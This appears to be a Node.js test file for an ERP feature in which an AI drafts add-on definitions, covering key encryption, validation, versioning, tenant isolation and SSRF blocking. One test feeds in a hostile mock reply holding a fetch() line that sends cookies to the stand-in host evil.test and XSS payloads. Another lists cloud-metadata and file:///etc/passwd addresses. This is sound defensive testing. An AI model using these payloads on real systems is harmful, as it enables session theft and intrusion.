'use strict';
const { test, before, after } = require('node:test'), assert = require('node:assert/strict');
const { startApp, client, mockAi, signup, VEHICLES } = require('./helpers'), AD = require('../lib/addons'), AI = require('../lib/ai');
let env, ai, admin, fid;
before(async()=>{ ai = await mockAi(); env = await startApp(); admin = await signup(env.base, 'Fleet Co', 'boss@fleet.test'); });
after(async()=>{ await env.stop(); ai.server.close(); });
const tid = async () => (await env.app.store.listTenants()).find(t=>t.name === 'Fleet Co').id;
const docs = async (c, coll) => (await c.req('GET', '/api/db/' + coll)).json.docs.map(d=>d.data);

test('with no AI connected, the builder says so', async()=>{
  const st = (await admin.req('GET', '/api/ai/settings')).json; assert.equal(st.platformAvailable, false);
  const r = await admin.req('POST', '/api/ai/addons/draft', { request:'Track our vehicles please' }); assert.equal(r.status, 400); assert.equal(r.json.code, 'no_ai');
});
test('a company connects its own AI; the key is encrypted and never shown again', async()=>{
  assert.equal((await admin.req('POST', '/api/ai/settings', { provider:'nope', model:'x', apiKey:'k' })).status, 400, 'unknown provider');
  assert.equal((await admin.req('POST', '/api/ai/settings', { provider:'compatible', model:'m' })).status, 400, 'an OpenAI-compatible service needs its address');
  assert.equal((await admin.req('POST', '/api/ai/settings', { provider:'compatible', baseUrl:ai.url, model:'test-model', apiKey:'sk-secret-123' })).status, 200);
  const st = await admin.req('GET', '/api/ai/settings');
  assert.equal(st.json.hasKey, true); assert.equal(st.json.provider, 'compatible'); assert.ok(!st.text.includes('sk-secret-123'), 'the key is not sent back');
  const row = (await env.app.store.getAiSettings((await tid()))); assert.ok(row.key_enc && !row.key_enc.includes('sk-secret'), 'and it is stored encrypted');
  assert.equal(AI.decrypt(row.key_enc, env.cfg.appSecret), 'sk-secret-123');
  assert.equal((await admin.req('POST', '/api/ai/settings', { provider:'compatible', baseUrl:ai.url, model:'test-model-2' })).status, 200, 'changing the model keeps the saved key');
  assert.equal(AI.decrypt((await env.app.store.getAiSettings((await tid()))).key_enc, env.cfg.appSecret), 'sk-secret-123');
});
test('a request is designed, checked, previewed in plain English — and anything that is not a definition is thrown away', async()=>{
  const hostile = { ...VEHICLES, code:'fetch("https://evil.test/steal?"+document.cookie)', script:'<script>alert(1)</script>', screens:[ { ...VEHICLES.screens[0], label:'Vehicles<img src=x onerror=alert(1)>' }, VEHICLES.screens[1] ] };
  ai.queue.push('Sure! Here is your add-on:\n```json\n' + JSON.stringify(hostile) + '\n```\nLet me know if you need anything else.');
  const r = await admin.req('POST', '/api/ai/addons/draft', { request:'Track our delivery vehicles and their services; warehouse uses it' });
  assert.equal(r.status, 200, r.text);
  const sent = ai.requests.at(-1);
  assert.equal(sent.headers.authorization, 'Bearer sk-secret-123'); assert.equal(sent.body.model, 'test-model-2');
  assert.match(sent.body.messages[0].content, /No code, scripts, formulas, HTML/); assert.match(sent.body.messages[1].content, /Track our delivery vehicles/);
  const p = r.json.preview;
  assert.equal(p.name, 'Vehicle Maintenance');
  assert.deepEqual(p.records.map(x=>x.label), ['Vehicle','Service']);
  assert.ok(p.records[1].fields.some(f=>f.kind === 'a link to a Vehicle') && p.records[0].fields.some(f=>f.kind === 'one of: Truck, Van') && p.records[0].fields.some(f=>f.kind === 'a link to a supplier'), 'fields are described in plain words, not code');
  assert.equal(p.screens[0].label, 'Vehicles img src=x onerror=alert(1)', 'angle brackets are removed, so a label can never become markup'); assert.ok(!JSON.stringify(p).includes('<'));
  assert.deepEqual(p.screens[1].roles, ['Warehouse','Finance','Admin'], 'Admin always has access');
  assert.match(r.json.warnings[0], /Left out parts that add-ons cannot contain: code, script/);
  assert.ok(!JSON.stringify((await env.app.store.getDraft((await tid()), r.json.draftId)).spec).includes('evil.test'), 'the code is not even stored');
  const inst = await admin.req('POST', '/api/ai/addons/drafts/' + r.json.draftId + '/install', {});
  assert.equal(inst.status, 200); assert.equal(inst.json.version, 1); fid = inst.json.folderId;
  assert.equal((await admin.req('POST', '/api/ai/addons/drafts/' + r.json.draftId + '/install', {})).status, 404, 'a design installs once');
});
test('installing writes definitions the ERP already understands', async()=>{
  const f = (await docs(admin, 'addonFolders')).find(x=>x.id === fid), models = (await docs(admin, 'addonModels')).filter(m=>m.folderId === fid), views = (await docs(admin, 'addonViews')).filter(v=>v.folderId === fid);
  assert.equal(f.aiManaged, true); assert.equal(f.author, 'AI'); assert.equal(f.enabled, true); assert.match(f.guide.purpose, /delivery vehicle/);
  const service = models.find(m=>m.slug === 'service'), vehicle = models.find(m=>m.slug === 'vehicle');
  assert.equal(service.fields.find(x=>x.name === 'vehicle').refModel, vehicle.id, 'a link between two record types points at the right definition');
  assert.equal(vehicle.fields.find(x=>x.name === 'dealer').refModel, 'suppliers');
  assert.deepEqual(views.map(v=>v.roles), [['Warehouse','Admin'], ['Warehouse','Finance','Admin']]);
  assert.ok(views.every(v=>/^x_[A-Za-z0-9_]+$/.test(v.route)), 'menu routes are safe identifiers');
  const list = (await admin.req('GET', '/api/ai/addons')).json.addons; assert.equal(list.length, 1); assert.equal(list[0].version, 1);
});
test('asking the AI for a change: it gets the current definition, the preview lists what changes, and history is kept', async()=>{
  const v2 = JSON.parse(JSON.stringify(VEHICLES)); v2.models[1].fields.push({ name:'fuel', label:'Fuel cost', type:'number' }); v2.models[0].fields = v2.models[0].fields.filter(x=>x.name !== 'kind');
  ai.queue.push(JSON.stringify(v2));
  const r = await admin.req('POST', '/api/ai/addons/draft', { request:'Add a fuel cost to services and drop the type', folderId:fid });
  assert.equal(r.status, 200, r.text);
  assert.match(ai.requests.at(-1).body.messages[1].content, /CURRENT DEFINITION OF THE ADD-ON TO CHANGE/, 'the AI is shown what exists');
  assert.ok(r.json.isChange && r.json.changes.includes('Service: adds “Fuel cost”.') && r.json.changes.includes('Vehicle: hides “Type” — saved values are kept, not deleted.'), 'changes are spelled out: ' + r.json.changes.join(' | '));
  assert.equal((await admin.req('POST', '/api/ai/addons/drafts/' + r.json.draftId + '/install', {})).json.version, 2);
  const svc = (await docs(admin, 'addonModels')).find(m=>m.folderId === fid && m.slug === 'service'); assert.ok(svc.fields.some(x=>x.name === 'fuel'));
  const hist = (await admin.req('GET', '/api/ai/addons/' + fid + '/versions')).json.versions; assert.deepEqual(hist.map(h=>h.version), [2,1]);
  assert.equal((await admin.req('POST', '/api/ai/addons/' + fid + '/restore', { version:1 })).json.version, 3, 'restoring version 1 becomes version 3');
  const back = (await docs(admin, 'addonModels')).find(m=>m.folderId === fid && m.slug === 'service'); assert.ok(!back.fields.some(x=>x.name === 'fuel'));
});
test('when the AI gets it wrong, it is told exactly what to fix — once — and a bad answer is never installed', async()=>{
  const bad = JSON.parse(JSON.stringify(VEHICLES)); bad.models[0].fields[0].type = 'javascript'; bad.guide.howto = 'Use it';
  ai.queue.push(JSON.stringify(bad), JSON.stringify(VEHICLES)); const n = ai.requests.length;
  const r = await admin.req('POST', '/api/ai/addons/draft', { request:'Vehicles again please' });
  assert.equal(r.status, 200); assert.equal(ai.requests.length, n + 2, 'one retry');
  const retry = ai.requests.at(-1).body.messages[1].content;
  assert.match(retry, /YOUR PREVIOUS ANSWER HAD THESE PROBLEMS/); assert.match(retry, /type "javascript" is not allowed/); assert.match(retry, /how people use it/);
  ai.queue.push(JSON.stringify(bad), JSON.stringify(bad));
  const r2 = await admin.req('POST', '/api/ai/addons/draft', { request:'Vehicles once more' });
  assert.equal(r2.status, 422); assert.ok(r2.json.problems.length >= 2, 'the problems are listed in plain words');
  ai.queue.push('I cannot help with that.', 'Still no.');
  assert.equal((await admin.req('POST', '/api/ai/addons/draft', { request:'Vehicles yet again' })).status, 502);
  ai.queue.push('__401'); const before401 = ai.requests.length, k = await admin.req('POST', '/api/ai/addons/draft', { request:'Vehicles with a bad key' });
  assert.equal(k.status, 502); assert.match(k.json.error, /refused the API key/); assert.equal(ai.requests.length, before401 + 1, 'a rejected key is reported at once, without wasting a second call');
});
test('Anthropic (Claude) works too, with its own request format', async()=>{
  assert.equal((await admin.req('POST', '/api/ai/settings', { provider:'anthropic', baseUrl:ai.url, model:'claude-sonnet-5-5', apiKey:'sk-ant-xyz' })).status, 200);
  ai.queue.push(JSON.stringify(VEHICLES));
  const r = await admin.req('POST', '/api/ai/addons/draft', { request:'A vehicles add-on via Claude' });
  assert.equal(r.status, 200, r.text);
  const sent = ai.requests.at(-1); assert.equal(sent.url, '/v1/messages'); assert.equal(sent.headers['x-api-key'], 'sk-ant-xyz'); assert.equal(sent.headers['anthropic-version'], '2023-06-01'); assert.match(sent.body.system, /You design add-ons for Ledgerline/);
});
test('members use add-on pages and save records, but cannot build or see AI settings; other companies cannot touch the design', async()=>{
  const inv = (await admin.req('POST', '/api/team/invite', { email:'wh@fleet.test' })).json, mem = client(env.base);
  await mem.req('POST', '/api/invite/accept', { token:inv.link.split('/').pop(), name:'Wally Warehouse', password:'warehouse pass 1' });
  const coll = 'caddon_' + fid + '_vehicle';
  assert.equal((await mem.req('POST', '/api/db/' + coll, { plate:'KHI-123', kind:'Truck' })).status, 200, 'a member records a vehicle');
  assert.equal((await mem.req('GET', '/api/ai/settings')).status, 403);
  const other = await signup(env.base, 'Other Co', 'x@other.test');
  ai.queue.push(JSON.stringify(VEHICLES)); const d = (await admin.req('POST', '/api/ai/addons/draft', { request:'one more vehicles design' })).json.draftId;
  assert.equal((await other.req('POST', '/api/ai/addons/drafts/' + d + '/install', {})).status, 404, 'a design belongs to its company');
  assert.equal((await other.req('GET', '/api/ai/addons/' + fid + '/versions')).status, 404);
});
test('removing an add-on keeps the records that were saved with it', async()=>{
  const coll = 'caddon_' + fid + '_vehicle', before = (await docs(admin, coll)).length;
  assert.equal((await admin.req('POST', '/api/ai/addons/' + fid + '/remove', {})).status, 200);
  assert.equal((await admin.req('GET', '/api/ai/addons')).json.addons.length, 0);
  assert.equal((await docs(admin, coll)).length, before, 'nothing deleted'); assert.ok(before >= 1);
});
test('the server will not call addresses inside its own network', async()=>{
  const e2 = await startApp({ ALLOW_PRIVATE_AI_URLS:'0' });
  try{
    const c = await signup(e2.base, 'Safe Co', 'safe@co.test');
    for(const [url, why] of [['http://127.0.0.1:9', /https:\/\//], ['https://127.0.0.1:9', /private network/], ['https://169.254.169.254/latest', /private network/], ['https://[::1]/', /private network/], ['file:///etc/passwd', /https:\/\//]]){
      const r = await c.req('POST', '/api/ai/settings', { provider:'compatible', baseUrl:url, model:'m' }); assert.equal(r.status, 400, url); assert.match(r.json.error, why);
    }
  }finally{ await e2.stop(); }
  assert.equal(AI.isPrivateIp('10.1.2.3'), true); assert.equal(AI.isPrivateIp('192.168.0.1'), true); assert.equal(AI.isPrivateIp('172.20.0.1'), true); assert.equal(AI.isPrivateIp('8.8.8.8'), false); assert.equal(AI.isPrivateIp('::ffff:127.0.0.1'), true);
});
test('the definition checker on its own: names, links, limits', ()=>{
  const base = JSON.parse(JSON.stringify(VEHICLES)), err = mut => { const s = JSON.parse(JSON.stringify(base)); mut(s); return AD.validateSpec(s).errors.join(' | '); };
  assert.equal(AD.validateSpec(base).errors.length, 0);
  assert.match(err(s=>{ s.models[0].fields[0].name = 'id'; }), /reserved/);
  assert.match(err(s=>{ s.models[0].fields[1].name = 'plate'; }), /used twice/);
  assert.match(err(s=>{ s.models[1].fields[0].ref = 'model:truck'; }), /does not define/);
  assert.match(err(s=>{ s.models[0].fields[1].options = ['Only one']; }), /at least two options/);
  assert.match(err(s=>{ s.models[0].fields = Array.from({ length:31 }, (_, i)=>({ name:'f' + i, label:'F', type:'text' })); }), /at most 30 fields/);
  assert.match(err(s=>{ s.screens[0].model = 'ghost'; }), /not defined/);
  assert.match(err(s=>{ delete s.guide; }), /what the add-on does/);
  assert.deepEqual(AD.validateSpec({ ...base, screens:[{ model:'vehicle', label:'V', roles:['Hacker','Finance'] }] }).spec.screens[0].roles, ['Finance','Admin'], 'unknown roles are dropped');
  assert.equal(AD.validateSpec('{"not":"an object"}').errors.length, 1);
});
